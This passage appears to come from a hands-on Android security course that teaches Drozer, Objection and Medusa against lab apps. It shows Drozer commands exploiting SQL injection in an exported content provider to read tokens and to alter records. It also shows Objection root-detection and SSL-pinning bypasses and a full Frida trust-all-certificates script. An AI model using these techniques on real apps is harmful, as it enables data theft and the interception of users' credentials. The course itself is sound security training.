No respone from content URI:      content://com.hackthebox.myapp.mycontentprovider/
No respone from content URI:      content://com.hackthebox.myapp.fileprovider

For sure accessible content URIs:
  content://com.hackthebox.myapp.mycontentprovider/users/
```

Based on the Drozer output, the URI `content://com.hackthebox.myapp.mycontentprovider/users/` is accessible to other apps. The `MyContentProvider` declares permissions for the paths `/`, `/tokens`, `/tokens/`, and `/users`, but not for `/users/` specifically. 

As we discussed earlier, Android's default access behavior depends on whether the provider is marked as `android:exported="true"`. Path-specific permissions (e.g., `readPermission` or `writePermission`) in the manifest determine which external apps can access certain URIs. These permissions don't block access outright but instead require the calling app to hold the declared permission. An app allowed to interact with restricted paths would need to declare the corresponding permissions in its own manifest.

```xml
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.otherapp">

    <!-- Permissions to access content provider in MyNoteBook app -->
    <uses-permission android:name="com.hackthebox.myapp.READ_TOKENS" />
    <uses-permission android:name="com.hackthebox.myapp.WRITE_TOKENS" />

    <application
        ...
        >
        <!-- App components like activities, services, etc. -->
    </application>
</manifest>
```

This means that if we reverse-engineer the target app and uncover the required permission names, a malicious app could potentially access these providers by declaring the same permissions in its own `AndroidManifest.xml`. Returning to our example, we can now use a module to scan the app for content providers vulnerable to SQL injection, just as we did earlier for path traversal.

```shell
dz> run scanner.provider.injection -a com.hackthebox.myapp

Attempting to run shell module
Scanning com.hackthebox.myapp...
Not Vulnerable:
  content://com.hackthebox.myapp.androidx-startup
  content://com.hackthebox.myapp.mycontentprovider/tokens/
  content://com.hackthebox.myapp.fileprovider/
  content://com.hackthebox.myapp.mycontentprovider/users
  content://com.hackthebox.myapp.mycontentprovider
  content://com.hackthebox.myapp.androidx-startup/
  content://com.hackthebox.myapp.mycontentprovider/tokens
  content://com.hackthebox.myapp.mycontentprovider/
  content://com.hackthebox.myapp.fileprovider

Injection in Projection:
  content://com.hackthebox.myapp.mycontentprovider/users/

Injection in Selection:
  content://com.hackthebox.myapp.mycontentprovider/users/
```

The scan shows that the content provider at `content://com.hackthebox.myapp.mycontentprovider/users/` is vulnerable to SQL injection via both the `Projection` and `Selection` parameters. In this context, `Projection` defines which columns are returned in a query, while `Selection` corresponds to the `WHERE` clause used to filter rows. Before moving on to manual SQL injection, let's run a module that automatically exploits the identified injection points and tries to enumerate the database tables.

```shell
dz> run scanner.provider.sqltables -a com.hackthebox.myapp

Attempting to run shell module
Scanning com.hackthebox.myapp...
Accessible tables for uri content://com.hackthebox.myapp.mycontentprovider/users/:
  android_metadata
  Users
  sqlite_sequence
  Passwords
```

This confirms that the `MyContentProvider` content provider uses the URI `content://com.hackthebox.myapp.mycontentprovider/users/` to interface with a database. We can use the following module to query the default table associated with this URI:

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/

Attempting to run shell module
| _id | name |
| 1   | John |
```

The output shows a single entry, suggesting that the `/users/` path maps to a `Users` table in the database. Since we know this provider is vulnerable to SQL injection, let's switch to JADX to inspect the app's source code and gather more details about the database structure.

```shell
jadx-gui myapp.apk
```

![Code editor showing MyContentProvider class extending ContentProvider, with URIs for users and tokens, and a UriMatcher setup.](images/module-281-040.png)

The decompiled code reveals the `MyContentProvider` class, which defines how URIs are mapped to different database resources. We see that the `AUTHORITY` is set to `com.hackthebox.myapp.mycontentprovider`, and URIs like `/users` and `/tokens` are handled separately. The `UriMatcher` maps these to integer codes (e.g., 100 for `users`, 101 for `tokens`), which the provider uses to route queries to the correct table.

Double-clicking into the `DatabaseHelper` class brings us to the section of code where the database is initialized.

![Code editor showing DatabaseHelper class extending SQLiteOpenHelper, with tables Tokens and Users, and methods for creating and upgrading the database.](images/module-281-039.png)

Here, we find that the app uses a database named `MyNoteBookDB`, which defines the tables `Users` and `Tokens`. The `Users` table includes the columns `_id` and `name`, while the `Tokens` table contains `_id` and `token`. With this knowledge, we can now exploit the SQL injection behavior to further read data from both tables. Let's use the following module to proceed.

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/ --projection "_id, name"

Attempting to run shell module
| _id | name |
| 1   | John |
```

This successfully reveals one entry in the table `Users`, confirming the output of the module `run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/`. Since we also know that the table `Tokens` includes the columns `_id` and `token`, let's modify our payload to fetch the content of this table as well.

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/ --projection "_id, name, (SELECT token FROM Tokens)"

Attempting to run shell module
| _id | name | (SELECT token FROM Tokens)       |
| 1   | John | gT8xZ4vPq3NhL0C1rF2sW6uYk5jM7eD9 |
```

This successfully reveals the token `gT8xZ4vPq3NhL0C1rF2sW6uYk5jM7eD9` for the user `John`.

#### Insert New Entry

Drozer can also exploit the vulnerable URI to insert new entries into the database.

```shell
dz> run app.provider.insert content://com.hackthebox.myapp.mycontentprovider/users/ --int _id 2 --string name test

Attempting to run shell module
Done.
```

Running a query to list the contents of the `Users` table will also display the new entry (`2, test`).

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/ --projection "_id, name"

Attempting to run shell module
| _id | name |
| 1   | John |
| 2   | test |
```

#### Update Existing Entries

Next, we'll use Drozer to update the name of the entry with `_id = 2`. This allows us to modify previously inserted records.

```shell
dz> run app.provider.update content://com.hackthebox.myapp.mycontentprovider/users/ --selection "_id=?" --selection-args 2 --string name doe 

Attempting to run shell module
Done.
```

Querying the table again confirms that the update was successful.

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/ --projection "_id, name"

Attempting to run shell module
| _id | name |
| 1   | John |
| 2   | doe  |
```

#### Delete Existing Entry

Finally, Drozer also supports deletion of records via the content provider interface. We'll delete the entry with `_id = 2` using the following command:

```shell
dz> run app.provider.delete content://com.hackthebox.myapp.mycontentprovider/users/ --selection "_id=?" --selection-args 2

Attempting to run shell module
Done.
```

Re-running the query confirms that the entry has been removed.

```shell
dz> run app.provider.query content://com.hackthebox.myapp.mycontentprovider/users/ --projection "_id, name"

Attempting to run shell module
| _id | name |
| 1   | John |
```

These operations demonstrate how Drozer can interact with exposed content providers to read, write, modify, and delete data.


# Objection
---

`Objection` is a runtime mobile instrumentation toolkit built on top of Frida, designed to help security testers dynamically assess Android and iOS applications without needing to recompile or root the device. It automates common tasks like bypassing jailbreak/root detection, dumping credentials, and hooking sensitive functions, making it ideal for real-time app manipulation and behavioral analysis.

#### Features

| **Feature**                 | **Description** |
|----------------------------|-----------------|
| `Patch Applications`       | Injects a Frida gadget into an APK to enable runtime instrumentation on non-rooted devices. Useful for persistent access via Objection or direct Frida use. |
| `Class and Method Discovery` | Enumerates loaded classes and their methods at runtime to gain insight into app logic and internal structure. |
| `Dynamic Argument Dumping` | Hook and log method arguments and return values as they are invoked, revealing real-time app behavior and data flow. |
| `Memory Inspection`        | Lists loaded native modules and their exported functions to aid in reverse engineering and native hook placement. |
| `SSL Pinning Bypass`       | Applies built-in techniques to bypass SSL/TLS certificate pinning and inspect encrypted traffic. |
| `Custom Script Execution`  | Runs custom Frida scripts to extend functionality or perform targeted instrumentation. |
| `Application Component Listing` | Enumerates app components such as Activities, Services, Broadcast Receivers, and Content Providers to identify exposed IPC endpoints. |

## Setting Up Objection
---

This example will primarily use an Android Virtual Device (AVD), although the process is compatible with any physical or emulated Android device. Let's begin by connecting to the device via ADB and installing the application.

```shell
adb connect

connected to 192.168.1.5:5001
```

Objection is open-source and available on [GitHub](https://github.com/sensepost/objection). We can also install it using Python's package manager, `pip3`.

```shell
pip3 install objection

<SNIP>
Successfully built objection frida-tools
Installing collected packages: tabulate, sqlparse, semver, frida, delegator.py, frida-tools, cli-helpers, litecli, objection
Successfully installed cli-helpers-2.3.1 delegator.py-0.1.1 frida-16.4.10 frida-tools-12.5.0 litecli-1.11.0 objection-1.11.0 semver-2.13.0 sqlparse-0.5.1 tabulate-0.9.0
```

Some of Objection's features depend on external tools like `apktool`, `zipalign`, and `apksigner`, so make sure they're properly installed before continuing. You'll also need `frida-server` running on the Android device. You can verify this by running the following command:


```shell
adb shell frida-server --version

16.3.3
```

If you're using an AVD, download the latest `frida-server` binary from the official [Frida GitHub releases](https://github.com/frida/frida/releases). Be sure to select the version that matches the device's CPU architecture. After downloading, rename the file, push it to a world-writable directory on the device, set the appropriate execution permissions, and start the server.

```shell
wget https://github.com/frida/frida/releases/download/16.4.10/frida-server-16.4.10-android-arm64.xz
adb root
unxz frida-server-16.4.10-android-arm64.xz
mv frida-server-16.4.10-android-arm64 frida-server
adb push frida-server /data/local/tmp/
adb shell chmod +x /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

[1] 99344
```

Let's also install `frida-tools`, so we can execute frida commands directly to the frida-server when needed.

```shell
pip3 install frida-tools
pip3 install frida==16.1.11

<SNIP>
Installing collected packages: frida
  Attempting uninstall: frida
    Found existing installation: frida 16.2.1
    Uninstalling frida-16.2.1:
      Successfully uninstalled frida-16.2.1
Successfully installed frida-16.1.11
```

The following command will display the tool's help menu, confirming its successful installation.

```shell
objection --help

Usage: objection [OPTIONS] COMMAND [ARGS]...

       _   _         _   _
   ___| |_|_|___ ___| |_|_|___ ___
  | . | . | | -_|  _|  _| | . |   |
  |___|___| |___|___|_| |_|___|_|_|
        |___|(object)inject(ion)
  
       Runtime Mobile Exploration
          by: @leonjza from @sensepost

  By default, communications will happen over USB, unless the --network option
  is provided.

Options:
  -N, --network            Connect using a network connection instead of USB.
  -h, --host TEXT          [default: 127.0.0.1]
  -p, --port INTEGER       [default: 27042]
  -ah, --api-host TEXT     [default: 127.0.0.1]
  -ap, --api-port INTEGER  [default: 8888]
  -g, --gadget TEXT        Name of the Frida Gadget/Process to connect to.
                           [default: Gadget]
  -S, --serial TEXT        A device serial to connect to.
  -d, --debug              Enable debug mode with verbose output. (Includes
                           agent source map in stack traces)
  --help                   Show this message and exit.

Commands:
  api          Start the objection API server in headless mode.
  device-type  Get information about an attached device.
  explore      Start the objection exploration REPL.
  patchapk     Patch an APK with the frida-gadget.so.
  patchipa     Patch an IPA with the FridaGadget dylib.
  run          Run a single objection command.
  signapk      Zipalign and sign an APK with the objection key.
  version      Prints the current version and exists.
```

## Runtime Exploration
---

The `explore` command in Objection launches an interactive REPL session, giving you direct access to the application's runtime environment. Within this session, you can execute JavaScript to inspect or modify app behavior, access data, and intercept function calls. In the sections that follow, we'll cover some of Objection’s most common use cases — including method hooking, altering return values, bypassing root and SSL pinning checks, and interacting with the Frida server on non-rooted devices.

#### Hooking Method's Return Value

The following is an online shopping application allowing the user to purchase products.

```shell
adb install myapp.apk

Performing Streamed Install
Success
```

![Supermarket app screen showing balance of $35, items like whole wheat bread and pita pockets priced at $5 each, discount code field, basket with 3 items, and 'Buy' button.](images/module-281-041.png)

With the Frida server already running on the device, we'll now focus on using Objection for dynamic analysis only, skipping any static inspection. While the target app is running, use the following Frida command to retrieve its package name.

```shell
frida-ps -Uai

  PID  Name           Identifier                             
-----  -------------  ---------------------------------------
11953  Chrome         com.android.chrome                     
11751  Files          com.google.android.documentsui         
 5676  Gmail          com.google.android.gm                  
 1614  Google         com.google.android.googlequicksearchbox
 1614  Google         com.google.android.googlequicksearchbox
 1647  Messages       com.google.android.apps.messaging      
11499  Phone          com.google.android.dialer              
  944  SIM Toolkit    com.android.stk                        
  945  Settings       com.android.settings                   
12283  Supermarket    com.example.supermarket                
<SNIP> 
```

We can now use the package name to start the application using Objection.

```shell
objection --gadget com.example.supermarket explore

Using USB device `Android Emulator 5554`
Agent injected and responds ok!

     _   _         _   _
 ___| |_|_|___ ___| |_|_|___ ___
| . | . | | -_|  _|  _| | . |   |
|___|___| |___|___|_| |_|___|_|_|
      |___|(object)inject(ion) v1.11.0

     Runtime Mobile Exploration
        by: @leonjza from @sensepost

[tab] for command suggestions
com.example.supermarket on (google: 14) [usb] # 
```

Let's break down the command above:

| **Command Argument**         | **Description** |
|-----------------------------|-----------------|
| `objection`                 | The main command-line interface for interacting with the Objection toolkit. |
| `--gadget`                  | Specifies the target app or process Objection should attach to. |
| `com.example.supermarket`   | The package name of the Android application being analyzed. |
| `explore`                   | Launches an interactive shell (REPL) for runtime exploration, allowing command execution and script injection directly into the app's memory space. |

Once in exploration mode, you can run any of Objection's built-in commands or custom scripts. Press `Tab` to view the list of available options.

```shell
com.example.supermarket on (google: 14) [usb] # android
```

![Command-line interface showing command suggestions for 'android', including options like 'cd', 'commands', 'env', and 'exit' with descriptions.](images/module-281-042.png)

From the drop-down menu, select `android` and press the `space` key. This will trigger a second drop-down menu listing subcommands available under the `android` namespace. As described, this gives us access to Android-specific runtime commands.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking
```

![Command-line interface showing 'android hooking' command suggestions, including 'clipboard', 'deoptimize', 'heap', 'intent', and 'keystore' with descriptions.](images/module-281-043.png)

Next, we choose the `hooking` command, which enables us to hook Java methods at runtime. Pressing `space` again reveals the options available under `hooking`.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking search
```

![Command-line interface showing 'android hooking search' command suggestions, including 'generate', 'get', 'list', 'set', and 'watch' with descriptions](images/module-281-044.png)

From here, we select the `search` option to scan the app for available classes and methods. Let's press `space` once more and choose `classes`, then press `return` to run the command.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking search classes
```

![Command-line interface showing 'android hooking search classes' command suggestions, including 'classes' and 'methods' with descriptions for searching Java classes and methods.](images/module-281-045.png)

At this point, the shell will display the prompt `android hooking search classes <name>`, where `<name>` refers to the application's package name. We'll finish the command by appending the correct package name and executing it.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking search classes com.example.supermarket

Note that Java classes are only loaded when they are used, so if the expected class has not been found, it might not have been loaded yet.
com.example.supermarket.MainActivity
com.example.supermarket.MainActivity$1
com.example.supermarket.MainActivity$2
com.example.supermarket.MainActivity$3
com.example.supermarket.MainActivity$4
com.example.supermarket.MainActivity$StableArrayAdapter

Found 6 classes
```

This reveals the class `com.example.supermarket.MainActivity,` among others. Let's continue by using the following command to list the methods of this class.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking search methods com.example.supermarket MainActivity

Note that Java classes are only loaded when they are used, so if the expected class has not been found, it might not have been loaded yet.
Found 25390 classes, searching methods (this may take some time)...
Filtering classes with MainActivity
com.example.supermarket.MainActivity.generateKey
com.example.supermarket.MainActivity.decrypt
com.example.supermarket.MainActivity.onCreate
com.example.supermarket.MainActivity.stringFromJNI
com.example.supermarket.MainActivity.stringFromJNI2
com.example.supermarket.MainActivity.stringFromJNI3
com.example.supermarket.MainActivity.updateList
com.example.supermarket.MainActivity$1.onClick
com.example.supermarket.MainActivity$2.afterTextChanged
com.example.supermarket.MainActivity$2.beforeTextChanged
com.example.supermarket.MainActivity$2.onTextChanged
com.example.supermarket.MainActivity$3.getView
com.example.supermarket.MainActivity$4.onItemClick
com.example.supermarket.MainActivity$StableArrayAdapter.getItemId
com.example.supermarket.MainActivity$StableArrayAdapter.hasStableIds

Found 15 methods
```

Since this class contains only a few methods, we can try hooking return values that may be triggered during app interaction. As an example, we'll target the `Discount code` field in the top-right corner of the app. To do this, we'll use the `watch` command, which allows us to monitor a specific method within a class and observe its behavior at runtime.

Let's see if we can hook the `decrypt()` method. After entering the command and pressing `space`, a list of candidate methods will appear. From there, we can select the appropriate one, as shown in the screenshot below.


![Command-line interface showing 'android hooking watch class_method com.example.supermarket.MainActivity.decrypt' with options: --dump-args, --dump-backtrace, --dump-return.](images/module-281-046.png)

To hook and capture the return value of a method, we can use the `--dump-return` flag.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking watch class_method com.example.supermarket.MainActivity.decrypt --dump-return

(agent) Attempting to watch class com.example.supermarket.MainActivity and method decrypt.
(agent) Hooking com.example.supermarket.MainActivity.decrypt(java.lang.String)
(agent) Registering job 260389. Type: watch-method for: com.example.supermarket.MainActivity.decrypt
```

Objection is now waiting for us to trigger the `decrypt()` method. Let's interact with the app by entering random text into the `Discount code` field.

![Supermarket app screen showing store interior, balance of $50, text input with 'test', and basket with 0 items.](images/module-281-047.png)

Back in the Objection console, we see the method being invoked along with its return value.

```shell
com.example.supermarket on (google: 14) [usb] # 

(agent) [260389] Called com.example.supermarket.MainActivity.decrypt(java.lang.String)
(agent) [260389] Return Value: HTB{d3crypt_r3turn_v4lue}
```

The `decrypt()` method was successfully hooked, and the return value `HTB{d3crypt_r3turn_v4lue}` was captured. You can exit exploration mode at any time using the `exit` command.

#### Additional Commands for Enumeration

Objection provides several commands for runtime enumeration of app components. For example, the [`android hooking list`](https://github.com/sensepost/objection/blob/master/objection/console/helpfiles/android.hooking.list.txt) subcommand can be used to display the application's registered Activities.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking list activities
com.example.supermarket.MainActivity

Found 1 classes
```

We can also use it to list the methods for any of the Activities we identified earlier.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking list class_methods com.example.supermarket.MainActivity

private java.security.Key com.example.supermarket.MainActivity.generateKey() throws java.lang.Exception
protected void com.example.supermarket.MainActivity.onCreate(android.os.Bundle)
public java.lang.String com.example.supermarket.MainActivity.decrypt(java.lang.String) throws java.lang.Exception
public native java.lang.String com.example.supermarket.MainActivity.stringFromJNI()
public native java.lang.String com.example.supermarket.MainActivity.stringFromJNI2()
public native java.lang.String com.example.supermarket.MainActivity.stringFromJNI3()
public void com.example.supermarket.MainActivity.updateList()

Found 7 method(s)
```

Similarly, we can gain visibility into the app's services.

```shell
com.hackthebox.myapp on (google: 14) [usb] # android hooking list services

androidx.room.MultiInstanceInvalidationService
com.hackthebox.myapp.CheckAppStateService

Found 2 classes
```

As well as app's receivers. 

```shell
com.hackthebox.myapp on (google: 14) [usb] # android hooking list receivers

androidx.profileinstaller.ProfileInstallReceiver
com.hackthebox.myapp.MyReceiver
com.hackthebox.myapp.SmsInterceptor
com.hackthebox.myapp.SmsInterceptor

Found 4 classes
```

All of the app's classes can be listed as well.

```shell
com.example.supermarket on (google: 14) [usb] # android hooking list classes
$Proxy0
[B
[C
[D
[F
[I
[J
[Landroid.accounts.Account;
[Landroid.accounts.AuthenticatorDescription;
[Landroid.animation.Animator;
[Landroid.animation.Keyframe$FloatKeyframe;
[Landroid.animation.Keyframe$IntKeyframe;
[Landroid.animation.Keyframe$ObjectKeyframe;
[Landroid.animation.Keyframe;
[Landroid.animation.PropertyValuesHolder;

<SNIP>
```

Note that the `list classes` command can produce a large amount of output. Use filters to avoid being overwhelmed and focus on relevant components.

#### Root Detection Bypass

In this example, we'll bypass the root detection mechanism used by a banking application. Start by installing and launching the app:

```shell
adb install myapp.apk

Performing Streamed Install
Success
```

When the app is started on a rooted device, it displays a toast message — `Device is Rooted` — and then immediately exits. Let's use Objection to bypass this detection.

```shell
objection --gadget com.hackthebox.myapp explore

Using USB device `Android Emulator 5554`
Agent injected and responds ok!

     _   _         _   _
 ___| |_|_|___ ___| |_|_|___ ___
| . | . | | -_|  _|  _| | . |   |
|___|___| |___|___|_| |_|___|_|_|
      |___|(object)inject(ion) v1.11.0

     Runtime Mobile Exploration
        by: @leonjza from @sensepost

[tab] for command suggestions
com.hackthebox.myapp on (google: 14) [usb] # 
```

Once in exploration mode, run the following to disable root checks:

```shell
com.hackthebox.myapp on (google: 14) [usb] # android root disable

(agent) Registering job 640242. Type: root-detection-disable
com.hackthebox.myapp on (google: 14) [usb] # (agent) [640242] File existence check for /system/app/Superuser.apk detected, marking as false.
(agent) [640242] File existence check for /sbin/su detected, marking as false.
(agent) [640242] File existence check for /system/bin/su detected, marking as false.
(agent) [640242] File existence check for /system/xbin/su detected, marking as false.
(agent) [640242] File existence check for /data/local/xbin/su detected, marking as false.
(agent) [640242] File existence check for /data/local/bin/su detected, marking as false.
(agent) [640242] File existence check for /system/sd/xbin/su detected, marking as false.
(agent) [640242] File existence check for /system/bin/failsafe/su detected, marking as false.
(agent) [640242] File existence check for /data/local/su detected, marking as false.
```

After launching the app again, you should see a toast notification: `Root Detection Bypassed!`

![MyBank app screen with login prompt using biometrics, 'Login' button, and message 'Root Detection Bypassed!' with link to terms and conditions.](images/module-281-048.png)

Objection bypasses root checks by intercepting file existence calls for common root indicators, such as `su` binaries and `Superuser.apk`. These checks are forced to return `false`, effectively hiding the rooted status from the app.

#### Altering Method Return Values

Objection can also modify the return values of hooked methods at runtime, a powerful technique for bypassing logic such as root detection.

Start by entering exploration mode again:

```shell
objection --gadget com.hackthebox.myapp explore

Using USB device `Android Emulator 5554`
Agent injected and responds ok!

     _   _         _   _
 ___| |_|_|___ ___| |_|_|___ ___
| . | . | | -_|  _|  _| | . |   |
|___|___| |___|___|_| |_|___|_|_|
      |___|(object)inject(ion) v1.11.0

     Runtime Mobile Exploration
        by: @leonjza from @sensepost

[tab] for command suggestions
com.hackthebox.myapp on (google: 14) [usb] # 
```

Next, enumerate the app's classes. Make sure to tap the app on the device to trigger the class loading.

```shell
com.hackthebox.myapp on (google: 14) [usb] # android hooking search classes com.hackthebox.myapp

Note that Java classes are only loaded when they are used, so if the expected class has not been found, it might not have been loaded yet.
com.hackthebox.myapp.MainActivity
com.hackthebox.myapp.MainActivity$1
com.hackthebox.myapp.MainActivity$2
com.hackthebox.myapp.R$id
com.hackthebox.myapp.R$layout

Found 5 classes
```

The relevant class appears to be `MainActivity`. Let's list its methods.


```shell
com.hackthebox.myapp on (google: 14) [usb] # android hooking search methods com.hackthebox.myapp MainActivity
Note that Java classes are only loaded when they are used, so if the expected class has not been found, it might not have been loaded yet.
Found 25473 classes, searching methods (this may take some time)...
Filtering classes with MainActivity
com.hackthebox.myapp.MainActivity.access$000
com.hackthebox.myapp.MainActivity.access$002
com.hackthebox.myapp.MainActivity.access$100
com.hackthebox.myapp.MainActivity.access$200
com.hackthebox.myapp.MainActivity.bytesToHex
com.hackthebox.myapp.MainActivity.checkRootMethod1
com.hackthebox.myapp.MainActivity.isAppSignatureValid
com.hackthebox.myapp.MainActivity.isDeviceRooted
<SNIP>
```

The method `isDeviceRooted()` is likely responsible for detecting root status. Let's hook it and override its return value.

```shell
com.hackthebox.myapp on (google: 14) [usb] # android hooking set return_value com.hackthebox.myapp.MainActivity.isDeviceRooted false

(agent) Attempting to modify return value for class com.hackthebox.myapp.MainActivity and method isDeviceRooted.
(agent) Hooking com.hackthebox.myapp.MainActivity.isDeviceRooted(android.content.Context)
(agent) Registering job 037368. Type: set-return for: com.hackthebox.myapp.MainActivity.isDeviceRooted
(agent) [037368] Return value was not false, setting to false.
```

This forces `isDeviceRooted()` to return `false` at runtime, even if the device is rooted.

![App screen with message 'You can login using biometrics', 'Login' button, 'Root Detection Bypassed!' notification, and link to terms and conditions.](images/module-281-050.png)

#### SSL Pinning Byapps

Some apps implement SSL pinning to prevent interception of HTTPS traffic. Objection includes built-in techniques to bypass common pinning implementations. In the example app below, credentials are submitted via a secure login form, but the password field is not visible to us.

![Login screen for Pinned app with fields for username and password, and a 'Login' button.](images/module-281-049.png)

Capturing the request using tools like Burp Suite won't work immediately, as the app uses SSL pinning to block traffic interception.

We'll bypass this protection by:

1. Configuring the Android device to route traffic through Burp (see `Intercepting API Calls` in the [Android Application Dynamic Analysis](https://academy.hackthebox.com/module/details/249) module).
2. Starting the Burp proxy and enabling interception.
3. Entering Objection exploration mode to inject the SSL pinning bypass.


Begin by confirming the app's package name.

```shell
frida-ps -Uai

 PID  Name               Identifier                             
----  -----------------  ---------------------------------------
9530  Calendar           com.google.android.calendar            
9613  Clock              com.google.android.deskclock           
1451  Google             com.google.android.googlequicksearchbox
1451  Google             com.google.android.googlequicksearchbox
9396  Pinned             com.example.pinned                     
<SNIP>
```

Then, use the package name to start Objection in exploration mode.

```shell
objection --gadget com.example.pinned explore

Checking for a newer version of objection...
Using USB device `Android Emulator 5554`
Agent injected and responds ok!

     _   _         _   _
 ___| |_|_|___ ___| |_|_|___ ___
| . | . | | -_|  _|  _| | . |   |
|___|___| |___|___|_| |_|___|_|_|
      |___|(object)inject(ion) v1.11.0

     Runtime Mobile Exploration
        by: @leonjza from @sensepost

[tab] for command suggestions
com.example.pinned on (google: 10) [usb] # 
```

Next, let's disable the SSL pinning mechanisms using the `sslpinning disable` command. After running the command, tap `Login` in the app to trigger the corresponding method.

```shell
com.example.pinned on (google: 14) [usb] # android sslpinning disable

(agent) Custom TrustManager ready, overriding SSLContext.init()
(agent) Found com.android.org.conscrypt.TrustManagerImpl, overriding TrustManagerImpl.verifyChain()
(agent) Found com.android.org.conscrypt.TrustManagerImpl, overriding TrustManagerImpl.checkTrustedRecursive()
(agent) Registering job 697547. Type: android-sslpinning-disable
com.example.pinned on (google: 14) [usb] # (agent) [697547] Called SSLContext.init(), overriding TrustManager with empty one.
```

Objection bypasses SSL pinning by injecting a custom `TrustManager` that overrides Android's default certificate validation. This includes hooking methods like:

- `SSLContext.init()`
- `TrustManagerImpl.verifyChain()`
- `TrustManagerImpl.checkTrustedRecursive()`

These are replaced with no-op implementations that trust any certificate. Once bypassed, Burp can intercept the login request and display sensitive parameters in plain text.

![Proxy tool showing HTTP POST request to pinned.com with username 'bnavarro' and password 'HTB{s1L_p1nn1ng_d1s4bl3d}' in the request body.](images/module-281-051.png)

#### Running Frida in Non-Rooted Devices


Frida typically requires root access to inject into apps. However, Objection provides a workaround by allowing you to patch the APK and embed the `Frida Gadget` directly into the application. This makes it possible to perform runtime instrumentation on non-rooted devices.

In the following example, we'll show how to bypass SSL pinning using this approach. Instead of relying on Objection's built-in commands, we'll import and execute a custom Frida script to gain more precise control over the behavior.

---

#### Importing Custom Scripts

Alongside its built-in commands for common tasks like root and SSL pinning bypass, Objection also supports the use of custom Frida scripts. This allows you to tailor your analysis to specific app behaviors or security mechanisms.

Begin by attaching to the app with Objection.

```shell
objection --gadget com.example.pinned explore

Using USB device `Android Emulator 5554`
Agent injected and responds ok!

     _   _         _   _
 ___| |_|_|___ ___| |_|_|___ ___
| . | . | | -_|  _|  _| | . |   |
|___|___| |___|___|_| |_|___|_|_|
      |___|(object)inject(ion) v1.11.0

     Runtime Mobile Exploration
        by: @leonjza from @sensepost

[tab] for command suggestions
com.example.pinned on (google: 14) [usb] # 
```

Next, prepare the script (`snippet.js`) to bypass the security mechanism.

```js
Java.perform(function () {
    console.log('Disabling SSL pinning.');

    // Attempt to bypass SSLContext
    var SSLContext = Java.use('javax.net.ssl.SSLContext');
    SSLContext.init.overload('[Ljavax.net.ssl.KeyManager;', '[Ljavax.net.ssl.TrustManager;', 'java.security.SecureRandom').implementation = function (keyManager, trustManager, secureRandom) {
        console.log('SSLContext.init() called');
        return this.init(keyManager, trustAllCerts, secureRandom);
    };

    // TrustManager that trusts all certificates
    var X509TrustManager = Java.use('javax.net.ssl.X509TrustManager');
    var TrustManager = Java.registerClass({
        name: 'dev.frida.TrustManager',
        implements: [X509TrustManager],
        methods: {
            checkClientTrusted: function (chain, authType) {},
            checkServerTrusted: function (chain, authType) {},
            getAcceptedIssuers: function () { return []; }
        }
    });

    // Create an array with our TrustManager
    var trustAllCerts = [TrustManager.$new()];

    // Prepare the TrustManager array to pass to SSLContext.init()
    var TrustManagerFactory = Java.use('javax.net.ssl.TrustManagerFactory');
    TrustManagerFactory.getTrustManagers.implementation = function () {
        console.log('TrustManagerFactory.getTrustManagers() called');
        return trustAllCerts;
    };

    // Bypass HttpsURLConnection
    var HttpsURLConnection = Java.use('javax.net.ssl.HttpsURLConnection');
    HttpsURLConnection.setDefaultSSLSocketFactory.implementation = function (socketFactory) {
        console.log('HttpsURLConnection.setDefaultSSLSocketFactory() called');
        return;
    };
    HttpsURLConnection.setSSLSocketFactory.implementation = function (socketFactory) {
        console.log('HttpsURLConnection.setSSLSocketFactory() called');
        return;
    };
    HttpsURLConnection.setDefaultHostnameVerifier.implementation = function (hostnameVerifier) {
        console.log('HttpsURLConnection.setDefaultHostnameVerifier() called');
        return;
    };
    HttpsURLConnection.setHostnameVerifier.implementation = function (hostnameVerifier) {
        console.log('HttpsURLConnection.setHostnameVerifier() called');
        return;
    };

    console.log('SSL pinning disabled.');
});
```

This script disables SSL pinning by:

- Overriding `SSLContext.init()` to inject a permissive `TrustManager`
- Hooking `TrustManagerFactory.getTrustManagers()` to return your custom implementation
- Nullifying `HttpsURLConnection`'s certificate and hostname verification methods

Finally, from the Objection shell, load your script and tap the `LOGIN` button in the app.

```shell
com.example.pinned on (google: 14) [usb] # import snippet_test.js

Disabling SSL pinning.
SSL pinning disabled.
TrustManagerFactory.getTrustManagers() called
SSLContext.init() called
TrustManagerFactory.getTrustManagers() called
```


![Proxy tool showing HTTP POST request to pinned.com with username 'bnavarro' and password 'HTB{cust0m_sS1_scr1pt!}' in the request body.](images/module-281-052.png)


# Medusa - Bypassing Security Mechanisms
---

`Medusa` is a binary instrumentation framework based on `Frida`, designed with an extensible and modular approach for dynamic analysis of Android and iOS applications. It automates many of the standard techniques used in security testing and reverse engineering, and is especially effective in real-time inspection of application behavior.

While tools like `Objection` offer high-level, REPL-based interaction for quick testing and bypasses, Medusa is engineered for deeper, more customizable workflows, supporting advanced hooking, scripting, and memory operations that allow for full control over the analysis process. The framework excels at examining key parts of the mobile attack surface.

Below are the main features of the framework.

#### Main Features

| **Feature** | **Description** |
|------------------|-----------------|
| `Module Management` | Manage custom modules with ease. Compile, import, remove, and stash them for reuse. Keyword-based searching is also supported. |
| `Hooking Capabilities` | Set hooks on all methods within a class or specific Java/native functions. Print arguments, return values, and stack traces to trace app behavior. |
| `Session Management` | Attach to running processes or spawn new app instances with persistent sessions. |
| `Library and Memory Operations` | List and load libraries, and perform memory operations including read, write, search, and dump on mapped regions. |
| `Class and Object Management` | Describe Java classes, read object field values, and snapshot runtime class states for inspection. |
| `Utility Commands` | Run shell commands, manage ADB connections, clear screen output, dump packages, and list installed apps or active system calls. |
